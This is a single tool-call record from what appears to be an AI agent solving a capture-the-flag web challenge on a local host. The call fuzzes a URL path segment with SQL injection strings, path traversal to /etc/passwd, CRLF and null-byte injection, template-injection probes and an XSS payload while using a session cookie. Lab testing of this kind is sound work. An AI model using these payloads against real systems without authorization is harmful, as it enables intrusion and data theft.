# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试username路径段的SQL注入、路径遍历、SSTI等payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 测试username路径段注入与遍历payload","directly_call_identifier":"fuzz_username_path_injection","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32783","concurrent":5,"headers":"Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.ahez1Q.UhmUbH2PZQpfv5slN3DRIsK-RV4","keyword":"flag","max-body-size":4096,"method":"GET","paths":"/password/test' OR '1'='1\n/password/test\" OR \"1\"=\"1\n/password/test%27%20OR%20%271%27%3D%271\n/password/test%22%20OR%20%221%22%3D%221\n/password/test'--\n/password/test' AND '1'='1\n/password/test' UNION SELECT 1--\n/password/..\n/password/../\n/password/..%2f\n/password/%2e%2e/\n/password/test/../../../etc/passwd\n/password/test%00\n/password/test%0a\n/password/test%0d%0a\n/password/{{7*7}}\n/password/${7*7}\n/password/\u003cscript\u003ealert(1)\u003c/script\u003e","redirect-times":0,"regexp-match":"(flag\\{|CTF|Welcome|user_id|password|John|Jane|Alice|Bob|admin|root|error|dashboard)","timeout":10},"human_readable_thought":"批量测试username路径段的SQL注入、路径遍历、SSTI等payload"}
```

